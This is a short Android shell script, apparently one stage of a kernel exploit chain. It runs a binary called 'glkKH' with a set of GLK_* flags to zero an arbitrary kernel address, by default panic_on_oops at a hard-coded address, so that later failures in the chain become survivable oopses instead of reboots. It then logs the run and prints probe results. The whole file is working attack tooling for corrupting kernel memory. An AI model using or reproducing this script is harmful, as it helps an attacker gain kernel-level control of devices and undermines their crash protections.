#!/system/bin/sh
# Leaf-zero an arbitrary address (default: panic_on_oops) so later chain
# failures become survivable oopses instead of reboots.
#   $1 = tag  $2 = target (hex, default panic_on_oops alias)
cd /data/local/tmp || exit 1
TAG=${1:-po}
T=${2:-ffffff800377d318}
LOG=/data/local/tmp/po_$TAG.log
echo "tag=$TAG target=$T uptime=$(cat /proc/uptime | cut -d' ' -f1)"
env GLK_TASK_PROBE=$T GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_DRIVE=1 GLK_ARM_CHILD=1 \
    timeout 400 ./glkKH --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
echo "  rc=$? uptime=$(cat /proc/uptime | cut -d' ' -f1)"
grep -E 'PROBE' "$LOG" | tail -6
